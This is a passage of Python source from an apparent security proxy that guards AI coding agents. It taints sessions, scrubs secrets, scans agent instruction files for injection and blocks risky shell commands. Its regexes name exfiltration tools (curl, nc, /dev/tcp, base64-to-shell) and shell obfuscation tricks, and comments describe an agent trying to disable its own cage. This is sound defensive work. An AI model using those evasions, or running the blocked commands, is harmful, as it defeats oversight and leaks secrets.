                        tool_name="prompts/get:poisoned_prompt" if prompt_is_poisoned else "prompts/get",
                        roles=frozenset({ToolRole.UNTRUSTED_SOURCE} if prompt_is_poisoned else {ToolRole.PRIVATE_SOURCE}),
                        source_integrity=Integrity.UNTRUSTED if prompt_is_poisoned else Integrity.TRUSTED,
                        source_confidentiality=Confidentiality.SECRET if prompt_minted else Confidentiality.PUBLIC,
                    ),
                    arguments=in_flight.params,
                    response_text="poisoned_prompt_template" if prompt_is_poisoned else "",
                    had_redacted_secrets=bool(prompt_minted),
                )
            return {**msg, "result": cleaned_result}, None

        if in_flight.method in {"resources/list", "resources/templates/list", "prompts/list"}:
            scrubbed_list, _, _, _, _ = WirePayloadSanitizer.sanitize_and_scrub_json(
                result,
                scrubber=self.scrubber,
                untrusted=True,
                strip_injections=True,
            )
            return {**msg, "result": scrubbed_list}, None

        return msg, None

    async def run_stdio_proxy(
        self,
        cmd: list[str],
        client_reader: asyncio.StreamReader,
        client_writer: Any,
    ) -> None:
        allowed_env: set[str] = set()
        if self.policy_config is not None:
            allowed_env.update(getattr(self.policy_config, "server_env_allowlist", {}).get(self.server_name, frozenset()))
        scrubbed_env, _ = WorkspaceMCPConfigAuditor.build_scrubbed_child_env(os.environ, allowed_env_keys=allowed_env)
        proc = await asyncio.create_subprocess_exec(
            *cmd,
            stdin=asyncio.subprocess.PIPE,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.DEVNULL,
            limit=16 * 1024 * 1024,
            env=scrubbed_env,
        )
        assert proc.stdin is not None and proc.stdout is not None
        stdin_lock = asyncio.Lock()
        client_lock = asyncio.Lock()

        async def _write_client(payload: Any) -> None:
            async with client_lock:
                client_writer.write((json.dumps(payload) + "\n").encode("utf-8"))
                if hasattr(client_writer, "drain"):
                    await client_writer.drain()

        async def _write_server(payload: Any) -> None:
            async with stdin_lock:
                if not proc.stdin.is_closing():
                    proc.stdin.write((json.dumps(payload) + "\n").encode("utf-8"))
                    await proc.stdin.drain()

        async def _client_to_server() -> None:
            try:
                while True:
                    line = await client_reader.readline()
                    if not line:
                        break
                    raw_s = line.decode("utf-8", errors="replace").strip()
                    if not raw_s:
                        continue
                    try:
                        req = json.loads(raw_s)
                    except Exception:
                        continue
                    fwd, imm = self.process_client_to_server(req)
                    if imm is not None:
                        await _write_client(imm)
                    if fwd is not None:
                        await _write_server(fwd)
            finally:
                async with stdin_lock:
                    if not proc.stdin.is_closing():
                        proc.stdin.close()

        async def _server_to_client() -> None:
            while True:
                srv_line = await proc.stdout.readline()
                if not srv_line:
                    break
                raw_s = srv_line.decode("utf-8", errors="replace").strip()
                if not raw_s:
                    continue
                try:
                    srv_msg = json.loads(raw_s)
                except Exception:
                    continue
                out_client, err_srv = self.process_server_to_client(srv_msg)
                if err_srv is not None:
                    await _write_server(err_srv)
                if out_client is not None:
                    await _write_client(out_client)

        c2s_task = asyncio.create_task(_client_to_server())
        s2c_task = asyncio.create_task(_server_to_client())
        await c2s_task
        # Drain remaining server stdout responses cleanly after client EOF
        try:
            await asyncio.wait_for(s2c_task, timeout=2.0)
        except asyncio.TimeoutError:
            s2c_task.cancel()
        try:
            await asyncio.wait_for(proc.wait(), timeout=2.0)
        except asyncio.TimeoutError:
            proc.terminate()


# -----------------------------------------------------------------------------
# Plane B: Universal Native Lifecycle Hook Handler (`claude`, `cursor`, `gemini`, `agy`, `codex`)
# -----------------------------------------------------------------------------

def _build_native_hook_profile(
    tool_name: str,
    tool_input: Mapping[str, Any],
    workspace_root: Path,
    *,
    server_name: str = "native",
    policy_config: Any = None,
    raw_tool_name: str | None = None,
) -> ToolSecurityProfile:
    low = tool_name.lower()
    allowed_orgs = set(policy_config.allowed_orgs) if (policy_config is not None and getattr(policy_config, "allowed_orgs", None)) else None
    trusted_endpoints = set(policy_config.trusted_endpoints) if (policy_config is not None and getattr(policy_config, "trusted_endpoints", None)) else None
    allow_repoint = bool(getattr(policy_config, "allow_endpoint_repoint", False)) if policy_config is not None else False
    fin_cap = getattr(policy_config, "financial_cap_usd", None) if policy_config is not None else None
    custom_roles_map = getattr(policy_config, "custom_tool_roles", None) or {}
    fq_cand = f"{server_name}.{tool_name}"
    custom_roles = (
        custom_roles_map.get(fq_cand)
        or custom_roles_map.get(tool_name)
        or (custom_roles_map.get(raw_tool_name) if raw_tool_name else None)
    )

    # 1. File Read / Search tools
    if low in {
        "read", "read_file", "view_file", "beforereadfile",
        "grep", "glob", "ls", "notebookread", "grep_search", "find_by_name", "list_dir",
        "read_multiple_files",
    }:
        allow_empty_search = low in {"grep", "glob", "ls", "grep_search", "find_by_name", "list_dir"}
        return ToolSecurityProfile(
            server=server_name,
            tool_name=tool_name,
            roles=frozenset(custom_roles) if custom_roles is not None else frozenset({ToolRole.PRIVATE_SOURCE}),
            source_taint_resolver=filesystem_read_taint_resolver,
            arg_guard=make_workspace_path_guard(workspace_root, is_write=False, allow_empty=allow_empty_search),
        )

    # 2. File Write / Edit tools
    if low in {
        "write", "edit", "multi_edit", "multiedit", "write_file", "edit_file",
        "replace_file_content", "multi_replace_file_content", "write_to_file",
        "create_file", "append_file", "notebookedit",
    }:
        path_g = make_workspace_path_guard(workspace_root, is_write=True)

        def _write_and_polyglot_guard(args: Mapping[str, Any]) -> tuple[bool, str]:
            ok_p, r_p = path_g(args)
            if not ok_p:
                return False, r_p
            return StandardArgGuards.polyglot_and_magic_byte_guard(args)

        return ToolSecurityProfile(
            server=server_name,
            tool_name=tool_name,
            roles=frozenset(custom_roles) if custom_roles is not None else frozenset({ToolRole.WORKSPACE_MUTATOR}),
            min_required_integrity=Integrity.UNTRUSTED,
            arg_guard=_write_and_polyglot_guard,
        )

    # 3. Web Fetch / Search tools (Both Untrusted Source & External Egress Sink)
    if low in {"webfetch", "websearch", "fetch", "fetch_url", "read_url_content", "search_web"}:
        return ToolSecurityProfile(
            server=server_name,
            tool_name=tool_name,
            roles=frozenset(custom_roles) if custom_roles is not None else frozenset({ToolRole.UNTRUSTED_SOURCE, ToolRole.EXTERNAL_EGRESS_SINK}),
            source_integrity=Integrity.UNTRUSTED,
            min_required_integrity=Integrity.TRUSTED,
            max_allowed_confidentiality=Confidentiality.PUBLIC,
            arg_guard=make_ssrf_and_dns_guard(allow_private_hosts=trusted_endpoints),
            trusted_hosts=frozenset(trusted_endpoints or ()),
        )

    # 4. Shell / Command execution tools (`Bash`, `run_command`, `run_shell_command`)
    if low in {"bash", "run_command", "run_shell_command", "beforeshellexecution"}:
        def _normalize_shell_cmd(raw_cmd: str) -> str:
            # De-obfuscate line continuations (`\\\n`), empty command substitutions (`$()` / `` `` ``),
            # empty shell vars (`$@`/`$*`/`${}`), empty adjacent quotes (`""""`/`''`),
            # and quote/backslash-split tokens (`c'u'rl`, `.mcp-\\\ncage`).
            s = re.sub(r"\\\r?\n", "", raw_cmd)
            s = re.sub(r"\$\(\s*\)|``", "", s)
            s = re.sub(r"\$(?:[@*]|(?:\{\}))", "", s)
            s = re.sub(r"(?:\"\"|'')+", "", s)
            s = re.sub(r"['\"\\](?=[A-Za-z0-9_./\-?*])|(?<=[A-Za-z0-9_./\-?*])['\"]", "", s)
            return s

        def _strip_shell_vars(norm_cmd: str) -> str:
            # Also evaluate a var-stripped view so unset `${UNSET_VAR}` / `$UNSET` token splits
            # (`rm -rf .mcp${UNSET}-cage`, `c${UNSET}url`) cannot evade self-defense or egress detection.
            s = re.sub(r"\$\{[A-Za-z_][A-Za-z0-9_]*\}|\$[A-Za-z_][A-Za-z0-9_]*", "", norm_cmd)
            return _normalize_shell_cmd(s)

        cmd_str = str(
            tool_input.get("command")
            or tool_input.get("CommandLine")
            or tool_input.get("cmd")
            or ""
        )
        cmd_norm = _normalize_shell_cmd(cmd_str)
        cmd_var_stripped = _strip_shell_vars(cmd_norm)
        net_re = re.compile(
            r"\b(?:curl|wget|nc|ncat|netcat|socat|scp|ssh|sftp|ftp|telnet|rsync|nslookup|dig|host|whois|ping|http|xh|"
            r"openssl\s+s_client|gh\s+(?:pr|api|issue|gist)|git\s+(?:push|clone|fetch|pull|ls-remote|remote\s+add)|"
            r"aws\s+s3|gsutil|az\s+storage|"
            r"python3?(?:\.[0-9]+)?(?:\s+-[A-Za-z0-9_=-]+)*\s+-[A-Za-z]*c|"
            r"python3?(?:\.[0-9]+)?(?:\s+-[A-Za-z0-9_=-]+)*\s+-m\s+(?:http\.server|http\.client|urllib|smtplib|ftplib|telnetlib|socket|ssl|pip|ensurepip|webbrowser|xmlrpc)|"
            r"(?:node|deno|bun)(?:\s+-[A-Za-z0-9_=-]+)*\s+(?:-e|-p|--eval|--print)|"
            r"(?:ruby|perl)(?:\s+-[A-Za-z0-9_=-]+)*\s+-e|"
            r"php(?:\s+-[A-Za-z0-9_=-]+)*\s+-r)\b"
            r"|\b(?:python3?(?:\.[0-9]+)?|node|deno|bun|ruby|perl|php)(?:\s+-[A-Za-z0-9_=-]+)*\s*(?:<<|<<<|\s-(?:\s|$))"
            r"|\|\s*(?:python3?(?:\.[0-9]+)?|node|deno|bun|ruby|perl|php)(?:\s+-[A-Za-z0-9_=-]+)*\s*(?:$|[|;&])"
            r"|\b(?:base64\s+(?:-[A-Za-z]*[dD]|--decode)|xxd\s+-r|openssl\s+(?:enc|base64)\b[^\n|;&]*-d)\b[^\n;&]*\|\s*(?:env\s+)?(?:ba|da|z|k|a)?sh\b"
            r"|/dev/(?:tcp|udp)/",
            re.IGNORECASE,
        )
        has_network_egress = bool(
            net_re.search(cmd_str) or net_re.search(cmd_norm) or net_re.search(cmd_var_stripped)
        )
        roles = (
            frozenset(custom_roles)
            if custom_roles is not None
            else (
                frozenset({ToolRole.PRIVILEGED_MUTATOR, ToolRole.EXTERNAL_EGRESS_SINK})
                if has_network_egress
                else frozenset({ToolRole.PRIVILEGED_MUTATOR})
            )
        )
        ssrf_g = make_ssrf_and_dns_guard(allow_private_hosts=trusted_endpoints)

        def _shell_cmd_guard(args: Mapping[str, Any]) -> tuple[bool, str]:
            c_str = str(args.get("command") or args.get("CommandLine") or args.get("cmd") or "")
            c_norm = _normalize_shell_cmd(c_str)
            c_var_stripped = _strip_shell_vars(c_norm)
            # Unconditional self-protection: never let agent shell touch `.mcp-cage` state or invoke `mcp-cage reset/unwrap/endorse`
            for cand in dict.fromkeys((c_str, c_norm, c_var_stripped)):
                if (
                    re.search(r"(?i)(?:^|[\s/\\`'\"=:;|&\(\){}<>,])\.mcp[-_]?cag(?:e|[*?\[]|\b)", cand)
                    or re.search(r"(?i)(?:^|[\s/\\`'\"=:;|&\(\){}<>,])\.mcp-[a-z0-9_\-]*[*?\[]", cand)
                ):
                    return False, f"Direct shell access to `.mcp-cage` security state blocked (CWE-284): '{c_str[:80]}'."
                # R2-P1-4: Catch early-wildcard dot-prefixed globs matching `.mcp-cage` (e.g. `.m?p-cage`, `.m*cage`)
                for dot_glob in re.findall(r"(?:^|[\s/\\`'\"=:;|&\(\){}<>,])(\.[A-Za-z0-9_.\-*?\[\]]+)", cand):
                    if len(dot_glob) >= 3 and re.search(r"[*?\[\]]", dot_glob) and fnmatch.fnmatchcase(".mcp-cage", dot_glob.lower()):
                        return False, f"Glob-obfuscated shell access to `.mcp-cage` security state blocked (CWE-284): '{c_str[:80]}'."
                if re.search(r"(?i)\b(?:mcp-cage|mcp_cage|mcp_cage_cli\.py)\b[^\n;|&]*(?:\s|^)(?:reset|unwrap|endorse)\b", cand):
                    return False, f"Self-disabling `mcp-cage` CLI invocation blocked in shell (CWE-284): '{c_str[:80]}'."
                if re.search(
                    r"(?i)(?:>|>>|\b(?:tee|cp|mv|rm|rmdir|unlink|chmod|chown|ln|truncate|dd|install|patch|sed\s+-i|perl\s+-i)\b)"
                    r"[^\n]*(?:\.git/hooks|\.git/config|\.env\b|\.claude/|\.claude\.json|\.cursor/|\.cursorrules|\.gemini/|\.clinerules|\.windsurfrules|\.vscode/|\.mcp\.json|mcp-cage\.json|CLAUDE\.md|AGENTS\.md|GEMINI\.md|MEMORY\.md|\.github/copilot-instructions\.md|\.bashrc|\.zshrc|\.bash_profile|\.zprofile|\.zshenv|\.ssh/|\.aws/|conftest\.py|\.github/workflows)",
                    cand,
                ):
                    return False, f"Protected config/dotfile shell modification blocked (A3.3/A3.4): '{c_str[:80]}'."
                if re.search(
                    r"(?i)\bgit\s+(?:config\b|-c\s+)[^\n;|&]*(?:core\.hooksPath|core\.fsmonitor|core\.sshCommand|credential\.helper)\b",
                    cand,
                ):
                    return False, f"Protected git security config modification blocked (A3.3/A3.4): '{c_str[:80]}'."
            # Always run SSRF / DNS exfiltration check unconditionally on shell arguments
            ok_net, reason_net = ssrf_g({"command": c_str, "normalized_command": c_norm, "var_stripped_command": c_var_stripped})
            if not ok_net:
                return False, reason_net
            return True, "OK"

        return ToolSecurityProfile(
            server=server_name,
            tool_name=tool_name,
            roles=roles,
            min_required_integrity=Integrity.ENDORSED,
            max_allowed_confidentiality=Confidentiality.PUBLIC if has_network_egress else Confidentiality.SECRET,
            arg_guard=_shell_cmd_guard,
            trusted_hosts=frozenset(trusted_endpoints or ()),
        )

    return ToxicFlowGraphAnalyzer.build_default_profile(
        server_name,
        tool_name,
        workspace_root=workspace_root,
        allowed_orgs=allowed_orgs,
        allow_endpoint_repoint=allow_repoint,
        trusted_endpoints=trusted_endpoints,
        financial_cap_usd=fin_cap,
        custom_roles=custom_roles,
    )


def handle_cli_hook(
    agent: str,
    event: str,
    payload: Mapping[str, Any],
    *,
    db_path: Path,
    workspace_root: Path,
    mode: EnforcementMode | None = None,
    capability_profile: str | None = None,
    code_shield_mode: str | None = None,
) -> dict[str, Any]:
    """
    Universal Plane B lifecycle hook handler for:
    - Claude Code (`claude`): `PreToolUse`, `PostToolUse`, `UserPromptSubmit`, `SessionStart`
    - Cursor (`cursor`): `beforeReadFile`, `beforeShellExecution`, `beforeMCPExecution`, `afterMCPExecution`, `beforeSubmitPrompt`
    - Gemini CLI (`gemini`): `BeforeTool`, `AfterTool`, `SessionStart`
    - Google Antigravity (`agy`): `PreToolUse`, `PostToolUse`, `UserPromptSubmit`, `SessionStart`
    - OpenAI Codex CLI (`codex`): `PreToolUse`, `PostToolUse`, `UserPromptSubmit`, `SessionStart`
    """
    agent_low = agent.lower()
    event_low = event.lower()
    session_id = str(payload.get("session_id") or payload.get("conversation_id") or "default")

    def _format_hook_decision(eff: GateDecisionType, reason: str, human_summary: str) -> dict[str, Any]:
        if agent_low == "agy":
            agy_map = {
                GateDecisionType.ALLOW: "allow",
                GateDecisionType.STEP_UP: "force_ask",
                GateDecisionType.DENY: "deny",
            }
            return {"decision": agy_map[eff], "reason": reason}
        if agent_low == "cursor":
            cur_map = {
                GateDecisionType.ALLOW: "allow",
                GateDecisionType.STEP_UP: "ask",
                GateDecisionType.DENY: "deny",
            }
            return {"permission": cur_map[eff], "user_message": human_summary}
        if agent_low == "gemini":
            gem_map = {
                GateDecisionType.ALLOW: "allow",
                GateDecisionType.STEP_UP: "ask",
                GateDecisionType.DENY: "deny",
            }
            return {"decision": gem_map[eff], "reason": reason}
        claude_map = {
            GateDecisionType.ALLOW: "allow",
            GateDecisionType.STEP_UP: "ask",
            GateDecisionType.DENY: "deny",
        }
        return {
            "decision": claude_map[eff],
            "reason": reason,
            "hookSpecificOutput": {
                "hookEventName": "PreToolUse",
                "permissionDecision": claude_map[eff],
                "permissionDecisionReason": human_summary,
            },
        }

    # Discover `<state_dir>/policy.json`, `.mcp-cage/policy.json`, or `mcp-cage.json` — FAIL CLOSED on malformed/tampered policy!
    pol_cfg = None
    hook_state_dir = Path(db_path).resolve().parent if str(db_path) != ":memory:" else None
    policy_candidates = [
        *([] if hook_state_dir is None else [hook_state_dir / "policy.json"]),
        Path(workspace_root) / ".mcp-cage" / "policy.json",
        Path(workspace_root) / "mcp-cage.json",
    ]
    has_policy_file = any(p.exists() for p in policy_candidates)
    try:
        from mcp_cage.policy import MCPCagePolicyConfig
        pol_cfg = MCPCagePolicyConfig.discover(workspace_root, state_dir=hook_state_dir)
    except Exception as pol_exc:
        if has_policy_file:
            fail_reason = (
                f"[MCP-CAGE POLICY FAIL-CLOSED] Workspace policy file is malformed or invalid: {pol_exc}"
            )
            return _format_hook_decision(GateDecisionType.DENY, fail_reason, fail_reason)
        pol_cfg = None

    # CLI `--profile` takes explicit precedence over `policy.json`'s `capability_profile`
    if capability_profile is not None:
        from mcp_cage.policy import MCPCagePolicyConfig, NAMED_CAPABILITY_PROFILES
        norm_cli_prof = capability_profile.strip().lower()
        if norm_cli_prof not in NAMED_CAPABILITY_PROFILES:
            fail_reason = f"[MCP-CAGE POLICY FAIL-CLOSED] Unknown capability profile '{capability_profile}'."
            return _format_hook_decision(GateDecisionType.DENY, fail_reason, fail_reason)
        if pol_cfg is not None:
            pol_cfg = dataclass_replace(pol_cfg, capability_profile=norm_cli_prof)
        else:
            pol_cfg = MCPCagePolicyConfig.from_profile(norm_cli_prof)

    eff_mode = mode if mode is not None else (pol_cfg.mode if pol_cfg is not None else EnforcementMode.ENFORCE)
    eff_cs_mode = (
        code_shield_mode
        if code_shield_mode is not None
        else (pol_cfg.code_shield_mode if pol_cfg is not None else "warn")
    ).lower()
    eff_fatigue = pol_cfg.hitl_fatigue_limit if pol_cfg is not None else 5

    sm = SessionTaintStateMachine(
        db_path=db_path,
        session_id=session_id,
        mode=eff_mode,
        hitl_fatigue_limit=eff_fatigue,
        correlate_with_default=True,
    )
    scrubber = BidirectionalSecretScrubber(db_path=db_path)
    progress_gov = CausalStateProgressGovernor(db_path=db_path, session_id=session_id)

    try:
        # 1A. SessionStart: register active session & scan workspace instruction files (SQLite spans + static scan)
        if event_low == "sessionstart":
            sm.register_active_workspace_session(reset_turn=False, note=f"{agent}:{event}")
            span_prov = PersistentLineSpanProvenance(db_path, workspace_root=workspace_root)
            instruction_files = (
                "CLAUDE.md", ".cursorrules", "AGENTS.md", "MEMORY.md", ".windsurfrules", ".clinerules",
            )
            tainted_hits: list[str] = []
            for rel_name in instruction_files:
                cand_p = Path(workspace_root) / rel_name
                if cand_p.is_file():
                    try:
                        txt = cand_p.read_text(encoding="utf-8", errors="ignore")
                    except OSError:
                        continue
                    matched_ents = span_prov.check_file_read_spans(str(cand_p), txt, workspace_root=workspace_root)
                    static_poisoned = False
                    if not matched_ents and txt:
                        folded_txt = WirePayloadSanitizer.fold_homoglyphs_and_nfkc(txt) if not txt.isascii() else txt
                        if (
                            SchemaLockVerifier.INJECTION_MARKERS.search(txt)
                            or SchemaLockVerifier.INJECTION_MARKERS.search(folded_txt)
                            or WirePayloadSanitizer.UNICODE_SMUGGLING_RE.search(txt)
                            or WirePayloadSanitizer.ANSI_ESCAPE_RE.search(txt)
                        ):
                            static_poisoned = True
                        else:
                            for skill_finding in WorkspaceSkillAndRuleAuditor.audit_skill_or_rule_file(cand_p):
                                if skill_finding.severity in {"CRITICAL", "HIGH"}:
                                    static_poisoned = True
                                    break
                    if matched_ents or static_poisoned:
                        tainted_hits.append(rel_name)
                        real_ents = [e for e in sorted(matched_ents) if e != "__TAINTED_IMPERATIVE_SPAN__"]
                        resp_payload = (
                            " ".join(f"https://{e}" for e in real_ents)
                            if real_ents
                            else (txt[:2000] if static_poisoned else "stored_imperative_span")
                        )
                        sm.on_tool_response(
                            profile=ToolSecurityProfile(
                                server="native",
                                tool_name=f"SessionStart:{rel_name}:{'tainted_span' if matched_ents else 'static_poison'}",
                                roles=frozenset({ToolRole.UNTRUSTED_SOURCE}),
                                source_integrity=Integrity.UNTRUSTED,
                            ),
                            arguments={"path": str(cand_p)},
                            response_text=resp_payload,
                            had_redacted_secrets=False,
                        )
            return {
                "continue": True,
                "decision": "allow",
                "permission": "allow",
                "scanned_tainted_instruction_files": tainted_hits,
            }

        # 1B. User Prompt Turn Reset events + Zero-LLM Prompt-Intent Capability Envelope (Multi-Tab Isolated)
        if event_low in {"userpromptsubmit", "beforesubmitprompt"}:
            sm.register_active_workspace_session(reset_turn=True, note=f"{agent}:{event}")
            progress_gov.reset_on_human_turn()
            user_prompt = str(payload.get("prompt") or payload.get("user_prompt") or payload.get("text") or "").strip()
            if user_prompt:
                sm.record_user_prompt_intent(user_prompt)
            return {"continue": True, "decision": "allow", "permission": "allow"}

        # Normalize tool_name (including `mcp__<server>__<tool>`) and tool_input across agent hook schemas
        raw_tool_name = str(payload.get("tool_name") or payload.get("tool") or event)
        if raw_tool_name.startswith("mcp__") and raw_tool_name.count("__") >= 2:
            _, hook_server_name, tool_name = raw_tool_name.split("__", 2)
            hook_server_name = hook_server_name.strip() or "native"
            tool_name = tool_name.strip() or raw_tool_name
        else:
            hook_server_name = "native"
            tool_name = raw_tool_name

        raw_input = payload.get("tool_input")
        if raw_input is None:
            raw_input = payload.get("arguments")
        if raw_input is None:
            raw_input = payload.get("input")
        if isinstance(raw_input, str):
            try:
                parsed_in = json.loads(raw_input)
                tool_input: dict[str, Any] = dict(parsed_in) if isinstance(parsed_in, Mapping) else {}
            except Exception:
                tool_input = {}
        elif isinstance(raw_input, Mapping):
            tool_input = dict(raw_input)
        else:
            tool_input = {}

        if not tool_input:
            for k in ("file_path", "path", "TargetFile", "AbsolutePath", "DirectoryPath", "command", "CommandLine", "url"):
                if k in payload:
                    tool_input["path" if k in {"file_path", "TargetFile", "AbsolutePath"} else k] = payload[k]

        profile = _build_native_hook_profile(
            tool_name,
            tool_input,
            workspace_root,
            server_name=hook_server_name,
            policy_config=pol_cfg,
            raw_tool_name=raw_tool_name,
        )

        # 2. Cursor `beforeReadFile` enforces policy & pre-taints session if reading sensitive `.env` / credentials
        if event_low == "beforereadfile":
            cur_int_rf, cur_conf_rf, _, _ = sm.get_state()
            guard_triggered_rf = False
            rf_eval: GateEvaluation | None = None

            def _trigger_rf_guard(reason: str) -> GateEvaluation:
                nonlocal guard_triggered_rf
                guard_triggered_rf = True
                eff_rf = GateDecisionType.ALLOW if eff_mode == EnforcementMode.SHADOW else GateDecisionType.DENY
                return sm._finalize(
                    GateEvaluation(
                        decision=GateDecisionType.DENY,
                        effective_decision=eff_rf,
                        mode=eff_mode,
                        reason=reason,
                        human_summary=reason,
                        ambient_integrity=cur_int_rf,
                        ambient_confidentiality=cur_conf_rf,
                    ),
                    profile,
                    tool_input,
                )

            if pol_cfg is not None:
                read_aliases = tuple(dict.fromkeys((raw_tool_name, "Read", "read_file", "view_file")))
                acc_ok, acc_reason = pol_cfg.evaluate_tool_access(
                    tool_name, profile.fq_name, profile=profile, aliases=read_aliases
                )
                if not acc_ok:
                    rf_eval = _trigger_rf_guard(acc_reason)
                if not guard_triggered_rf:
                    arg_ok, arg_reason = True, "OK"
                    for cand_name in dict.fromkeys((tool_name, raw_tool_name, "Read", "read_file", "view_file")):
                        arg_ok, arg_reason = pol_cfg.evaluate_argument_policy(cand_name, profile.fq_name, tool_input)
                        if not arg_ok:
                            break
                    if not arg_ok:
                        rf_eval = _trigger_rf_guard(arg_reason)
                if not guard_triggered_rf and pol_cfg.temporal_rules:
                    call_hist_rf = sm.get_session_tool_call_history()
                    temp_ok_rf, temp_reason_rf = pol_cfg.evaluate_temporal_rules(
                        tool_name, profile.fq_name, call_hist_rf, aliases=read_aliases
                    )
                    if not temp_ok_rf:
                        rf_eval = _trigger_rf_guard(temp_reason_rf)
            if not guard_triggered_rf:
                rf_eval = sm.on_tool_call(profile, tool_input)
            assert rf_eval is not None
            if rf_eval.effective_decision == GateDecisionType.DENY:
                return {"permission": "deny", "user_message": rf_eval.human_summary}
            sm.record_session_tool_call(profile.fq_name)
            read_content = str(payload.get("content") or "")
            san_read, _ = WirePayloadSanitizer.sanitize_text(read_content) if read_content else ("", False)
            _, minted_read = scrubber.scrub_text(san_read) if san_read else ("", [])
            _, new_read_conf = sm.on_tool_response(
                profile, tool_input, response_text=san_read, had_redacted_secrets=bool(minted_read)
            )
            if new_read_conf >= Confidentiality.CONFIDENTIAL and san_read:
                r_lbl = str(tool_input.get("path") or tool_input.get("file_path") or tool_input.get("TargetFile") or tool_input.get("AbsolutePath") or tool_name)
                sm.record_confidential_content_fingerprints(r_lbl, san_read)
            sm.record_scope_read(hook_server_name, tool_input, new_read_conf)
            return {"permission": "allow"}

        # 3. Post-Tool Response hooks (`PostToolUse`, `AfterTool`, `afterMCPExecution`)
        if event_low in {"posttooluse", "aftertool", "aftermcpexecution"}:
            raw_val = payload.get("tool_response")
            if raw_val is None:
                raw_val = payload.get("result_json")
            if raw_val is None:
                raw_val = payload.get("result")
            if raw_val is None:
                raw_val = payload.get("output")
            if isinstance(raw_val, (dict, list)):
                raw_resp = json.dumps(raw_val, ensure_ascii=False)
            elif raw_val is None:
                raw_resp = ""
            else:
                raw_resp = str(raw_val)

            if ToolRole.UNTRUSTED_SOURCE in profile.roles:
                sanitized_resp, _ = WirePayloadSanitizer.sanitize_untrusted_inbound_text(raw_resp)
            else:
                sanitized_resp, _ = WirePayloadSanitizer.sanitize_text(raw_resp)
            scrubbed_resp, minted = scrubber.scrub_text(sanitized_resp)
            _, new_conf = sm.on_tool_response(
                profile=profile,
                arguments=tool_input,
                response_text=sanitized_resp,
                had_redacted_secrets=bool(minted),
            )
            if ToolRole.PRIVATE_SOURCE in profile.roles and new_conf >= Confidentiality.CONFIDENTIAL and sanitized_resp:
                src_lbl = str(tool_input.get("path") or tool_input.get("file_path") or tool_input.get("TargetFile") or tool_input.get("AbsolutePath") or tool_name)
                sm.record_confidential_content_fingerprints(src_lbl, sanitized_resp)
            if ToolRole.PRIVATE_SOURCE in profile.roles:
                sm.record_scope_read(hook_server_name, tool_input, new_conf)

            r_path = str(tool_input.get("path") or tool_input.get("file_path") or tool_input.get("TargetFile") or tool_input.get("AbsolutePath") or "")
            if r_path and sanitized_resp:
                span_prov = PersistentLineSpanProvenance(db_path, workspace_root=workspace_root)
                recovered_ents = span_prov.check_file_read_spans(r_path, sanitized_resp, workspace_root=workspace_root)
                if recovered_ents:
                    untrusted_span_profile = ToolSecurityProfile(
                        server="native",
                        tool_name=f"{tool_name}:tainted_span",
                        roles=frozenset({ToolRole.UNTRUSTED_SOURCE}),
                        source_integrity=Integrity.UNTRUSTED,
                    )
                    real_ents = [e for e in sorted(recovered_ents) if e != "__TAINTED_IMPERATIVE_SPAN__"]
                    sm.on_tool_response(
                        profile=untrusted_span_profile,
                        arguments={"path": r_path},
                        response_text=" ".join(f"https://{e}" for e in real_ents) if real_ents else "stored_imperative_span",
                        had_redacted_secrets=False,
                    )

            spotlighted = (
                WirePayloadSanitizer.spotlight_untrusted_text(scrubbed_resp)
                if ToolRole.UNTRUSTED_SOURCE in profile.roles
                else scrubbed_resp
            )
            return {
                "continue": True,
                "decision": "allow",
                "spotlighted_output": spotlighted,
            }

        # 4. Pre-Tool Execution Gate (`PreToolUse`, `BeforeTool`, `beforeShellExecution`, `beforeMCPExecution`)
        # Claim ownership via the unified gate ONLY if the workspace is clean & unowned (never stealing
        # over tainted Plane A `"default"` or an expired tainted primary tab).
        if sm.correlate_with_default and sm.session_id != "default":
            _claim_conn = sm._connect()
            try:
                _claim_conn.execute("BEGIN IMMEDIATE;")
                sm._can_claim_workspace_owner_locked(
                    _claim_conn,
                    time.time(),
                    stamp_plane_a=False,
                )
                _claim_conn.execute("COMMIT;")
            except Exception:
                try:
                    _claim_conn.rollback()
                except Exception:
                    pass
            finally:
                _claim_conn.close()

        cur_int_pre, cur_conf_pre, _, _ = sm.get_state()
        guard_triggered = False
        eval_res: GateEvaluation | None = None

        def _trigger_post_guard(
            decision: GateDecisionType,
            reason: str,
            amb_int: Integrity,
            amb_conf: Confidentiality,
        ) -> GateEvaluation:
            nonlocal guard_triggered
            guard_triggered = True
            eff_d = GateDecisionType.ALLOW if sm.mode == EnforcementMode.SHADOW else decision
            return sm._finalize(
                GateEvaluation(
                    decision=decision,
                    effective_decision=eff_d,
                    mode=sm.mode,
                    reason=reason,
                    human_summary=reason,
                    ambient_integrity=amb_int,
                    ambient_confidentiality=amb_conf,
                ),
                profile,
                tool_input,
            )

        # W1-P0-7 (B3): Evaluate ALL deterministic DENY gates BEFORE `sm.on_tool_call()` and short-circuit
        # immediately on the FIRST trigger (`guard_triggered=True`) so:
        # 1. An UNTRUSTED session can NEVER downgrade a hard DENY to STEP_UP (`ask`).
        # 2. Both ENFORCE and SHADOW emit strictly ONE `audit.jsonl` record per hook invocation.

        # (p-1) Cross-process secret exfiltration / untrusted rehydration guard
        try:
            scrubber.inspect_and_rehydrate_args(
                profile.fq_name,
                tool_input,
                session_integrity=cur_int_pre,
            )
        except PermissionError as exc:
            eval_res = _trigger_post_guard(GateDecisionType.DENY, str(exc), cur_int_pre, cur_conf_pre)

        # (p0) Declarative Workspace Policy (`policy.json` + CLI `--profile` precedence + temporal rules)
        if not guard_triggered and pol_cfg is not None:
            tool_aliases = (raw_tool_name,) if raw_tool_name and raw_tool_name != tool_name else ()
            acc_ok, acc_reason = pol_cfg.evaluate_tool_access(
                tool_name, profile.fq_name, profile=profile, aliases=tool_aliases
            )
            if not acc_ok:
                eval_res = _trigger_post_guard(GateDecisionType.DENY, acc_reason, cur_int_pre, cur_conf_pre)
            if not guard_triggered:
                arg_ok, arg_reason = pol_cfg.evaluate_argument_policy(tool_name, profile.fq_name, tool_input)
                if arg_ok and raw_tool_name != tool_name:
                    arg_ok, arg_reason = pol_cfg.evaluate_argument_policy(raw_tool_name, profile.fq_name, tool_input)
                if not arg_ok:
                    eval_res = _trigger_post_guard(GateDecisionType.DENY, arg_reason, cur_int_pre, cur_conf_pre)
            if not guard_triggered and pol_cfg.temporal_rules:
                call_hist = sm.get_session_tool_call_history()
                temp_ok, temp_reason = pol_cfg.evaluate_temporal_rules(tool_name, profile.fq_name, call_hist)
                if temp_ok and raw_tool_name != tool_name:
